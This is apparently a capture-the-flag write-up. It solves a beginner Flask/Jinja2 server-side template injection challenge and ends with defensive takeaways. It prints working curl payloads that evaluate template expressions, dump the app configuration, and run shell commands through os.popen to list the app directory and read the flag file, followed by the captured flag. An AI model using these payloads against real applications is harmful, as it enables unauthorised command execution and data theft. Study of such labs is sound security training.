# OWASP Level 0x16 – Server-Side Template Injection

**Category:** Web  
**Vulnerability:** Server-Side Template Injection (SSTI)  
**CWE:** CWE-1336 – Improper Neutralization of Special Elements Used in a Template Engine  
**Difficulty:** Beginner

## 1. Understanding the Challenge

The challenge presented a page asking:

> What is your name?

It also instructed us to send a GET request with our name.

I first tested a normal input:

```text
http://51.20.129.205:5022/?name=test
```

The application responded:

```text
Hey! Nice to meet you, test
```

I then tried HTML and JavaScript tags, but they were displayed literally instead of being executed.

Next, I inspected the response using `curl -i`:

```bash
curl -i "http://51.20.129.205:5022/?name=test"
```

The response headers revealed:

```text
Server: Werkzeug/2.0.2 Python/3.9.1
```

This indicated that the backend was using Python and Werkzeug, making Flask and its Jinja2 template engine worth investigating.

## 2. Confirming SSTI

I tested whether the application evaluated template expressions by sending:

```bash
curl -sG "http://51.20.129.205:5022/" --data-urlencode 'name={{7*7}}'
```

The response contained:

```text
Hey! Nice to meet you, 49
```

Instead of displaying `{{7*7}}`, the server evaluated the expression and returned `49`.

This confirmed a **Server-Side Template Injection (SSTI)** vulnerability.

## 3. Exploring Flask Configuration

To investigate the template environment further, I tried:

```bash
curl -sG "http://51.20.129.205:5022/" --data-urlencode 'name={{config}}'
```

The response exposed Flask's configuration, including entries such as:

```text
'ENV': 'production'
'DEBUG': True
'SECRET_KEY': None
```

This further confirmed that the application was using Flask with Jinja2.

## 4. Accessing the Operating System

Since Jinja2 expressions were being evaluated, I used Python object traversal to access the operating-system module.

I first executed:

```bash
curl -sG "http://51.20.129.205:5022/" --data-urlencode "name={{cycler.__init__.__globals__.os.popen('pwd').read()}}"
```

The response returned:

```text
/app
```

This revealed the application's working directory.

## 5. Finding the Flag File

Next, I listed the contents of `/app`:

```bash
curl -sG "http://51.20.129.205:5022/" --data-urlencode "name={{cycler.__init__.__globals__.os.popen('ls -la /app').read()}}"
```

The output revealed:

```text
total 20
drwxr-xr-x 4 py-app py-app 4096 May  1  2025 .
drwxr-xr-x 1 root   root   4096 Nov 30 21:13 ..
-rw-r--r-- 1 py-app py-app   39 Dec 12 16:28 flag.txt
drwxr-xr-x 2 py-app py-app 4096 May  1  2025 services
drwxr-xr-x 2 py-app py-app 4096 May  1  2025 templates
```

We found the flag file at:

```text
/app/flag.txt
```

## 6. Retrieving the Flag

Finally, I used the same SSTI technique to execute `cat` and read the file:

```bash
curl -sG "http://51.20.129.205:5022/" --data-urlencode "name={{cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read()}}"
```

The application returned the flag directly in its response.

## 7. Flag

```text
oswap{448d426e3ab6525ada8a771ef033441d}
```

## 8. Understanding the Vulnerability

Server-Side Template Injection occurs when an application inserts untrusted user input into a server-side template in an unsafe way.

In this challenge, our input was interpreted by Jinja2 as a template expression rather than treated as ordinary text.

We first demonstrated this using `{{7*7}}`. We then accessed Python's `os` module through Jinja2's object environment and used `os.popen()` to execute operating-system commands.

This allowed us to inspect the application directory and read the flag file.

## 9. Key Takeaways

- Never treat untrusted user input as a template expression.
- Use secure template rendering practices and keep user input separate from template source.
- SSTI can expose application configuration and potentially lead to server-side command execution.
- Werkzeug and Python response headers can provide useful clues about the underlying technology.
